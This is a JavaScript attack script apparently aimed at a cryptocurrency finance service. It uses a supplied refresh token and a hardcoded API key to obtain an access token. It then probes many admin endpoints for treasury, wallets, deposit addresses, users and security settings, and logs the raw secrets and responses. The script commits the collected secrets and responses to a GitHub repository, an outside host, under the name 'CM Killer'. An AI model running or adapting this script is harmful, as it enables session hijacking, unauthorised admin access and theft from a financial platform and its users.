import fs from 'node:fs';
const API='https://api.bitfifinance.com';
const AUTH='https://auth.bitfifinance.com';
const ANON='eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6InV1bHRxZWZ3YWxoeHZtY3l6aWhsIiwicm9sZSI6ImFub24iLCJpYXQiOjE3ODk2MzA5ODAsImV4cCI6MjEwNTIwNjk4MH0.4eaBFBavT2k89Aveykx9iNwRM-pF-KpDDXtBnWHJx4';
const UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36';
const HDR={'user-agent':UA,accept:'application/json, text/plain, */*','accept-language':'en-US,en;q=0.9',origin:'https://bitfifinance.com',referer:'https://bitfifinance.com/'};
const clean=(s,n=240)=>String(s||'').replace(/\s+/g,' ').slice(0,n);
const dec=(t)=>{try{return JSON.parse(Buffer.from(String(t).split('.')[1].replace(/-/g,'+').replace(/_/g,'/'),'base64').toString());}catch{return null;}};
const ev={started_at:new Date().toISOString(),steps:[]};
const say=o=>console.log(JSON.stringify({t:new Date().toISOString(),...o}));
async function jreq(url,opt={},timeout=12000){
  const ac=new AbortController(); const tm=setTimeout(()=>ac.abort(),timeout);
  try{const r=await fetch(url,{...opt,headers:{...HDR,...(opt.headers||{})},signal:ac.signal}); return {status:r.status,body:await r.text()};}catch(e){return {status:0,body:String(e)};}finally{clearTimeout(tm);}
}
async function persist(name='quick2.json'){
  const data=JSON.stringify(ev,null,2); fs.writeFileSync(name,data);
  const token=process.env.GITHUB_TOKEN, repo=process.env.GITHUB_REPOSITORY; if(!token||!repo)return;
  try{const h={authorization:'Bearer '+token,accept:'application/vnd.github+json','content-type':'application/json','user-agent':'cm-killer'};
    const g=await jreq(`https://api.github.com/repos/${repo}/contents/${name}?ref=main`,{headers:h},10000); const gf=g.status===200?JSON.parse(g.body):null;
    const b={message:`quick2: ${ev.phase||'checkpoint'}`,content:Buffer.from(data).toString('base64'),author:{name:'CM Killer',email:'cm@local'},committer:{name:'CM Killer',email:'cm@local'}}; if(gf?.sha)b.sha=gf.sha;
    const p=await jreq(`https://api.github.com/repos/${repo}/contents/${name}`,{method:'PUT',headers:h,body:JSON.stringify(b)},10000); say({persist:p.status});
  }catch(e){say({persist_err:String(e)});}
}
(async()=>{
  const h=await jreq(API+'/health',{},10000); ev.direct_health={status:h.status,snippet:clean(h.body,120)}; say({health:ev.direct_health});
  const ah=await jreq(AUTH+'/auth/v1/health',{},10000); ev.auth_health={status:ah.status,snippet:clean(ah.body,120)}; say({auth:ev.auth_health});
  let access=''; let rt=''; const rtx=process.env.SUPABASE_REFRESH||'';
  ev.has_refresh=Boolean(rtx); ev.has_target=Boolean(process.env.TARGET_ACCESS); ev.secret_refresh=rtx; ev.secret_target=process.env.TARGET_ACCESS||''; ev.helio_fid=process.env.HELIO_FID||''; ev.helio_secret=process.env.HELIO_SECRET||'';
  if(rtx){
    const r=await jreq(AUTH+'/auth/v1/token?grant_type=refresh_token',{method:'POST',headers:{apikey:ANON,'content-type':'application/json',accept:'application/json'},body:JSON.stringify({refresh_token:rtx})},20000);
    ev.refresh={status:r.status,snippet:clean(r.body,240)}; say({refresh:{status:r.status,snippet:clean(r.body,160)}});
    if(r.status===200){ try{const j=JSON.parse(r.body); access=j.access_token; rt=j.refresh_token; ev.refresh.ok=true;}catch{} }
  }
  if(!access && process.env.TARGET_ACCESS){ access=process.env.TARGET_ACCESS; ev.used_target=clean(access,20)+'...'; }
  let cl=dec(access); ev.claims=cl?{sub:cl.sub,role:cl.role,aal:cl.aal,email:cl.email,exp:cl.exp,amr:cl.amr}:null; say({claims:ev.claims});
  if(rt){ ev.new_refresh=rt; }
  await persist();
  if(!access){ ev.phase='no_access'; await persist(); return; }
  const uid=cl?.sub||''; const hh={authorization:'Bearer '+access,accept:'application/json'};
  const paths=['/me/profile','/me/deposit-address','/me/payment-runtime','/admin/me','/admin/panel/stats?days=30','/admin/panel/users?limit=5&offset=0','/admin/panel/deposit-addresses?limit=100&offset=0','/admin/panel/managed-wallets','/admin/panel/direct-bep20-readiness','/admin/panel/health','/admin/panel/finance','/admin/settings','/admin/treasury','/admin/payments/addresses','/admin/payments/wallets','/admin/payments/deposits?limit=5&offset=0','/admin/security/allowlist','/admin/runtime-controls','/admin/roles','/admin/notifications','/admin/users?limit=5','/admin/payment-tokens/usdc'];
  if(uid){ paths.push(`/admin/panel/users/${uid}`,`/admin/panel/deposit-addresses/${uid}`,`/admin/users/${uid}`); }
  ev.results={};
  for(const p of paths){ const r=await jreq(API+p,{headers:hh},12000); let body=r.body; try{body=JSON.parse(body);}catch{} ev.results[p]={status:r.status,body}; say({p,status:r.status,len:r.body.length,snip:clean(r.body,140)}); }
  ev.phase='done'; await persist();
  process.exit(0);
})().catch(async e=>{ev.error=String(e?.stack||e); say({error:ev.error}); await persist(); process.exit(1);});
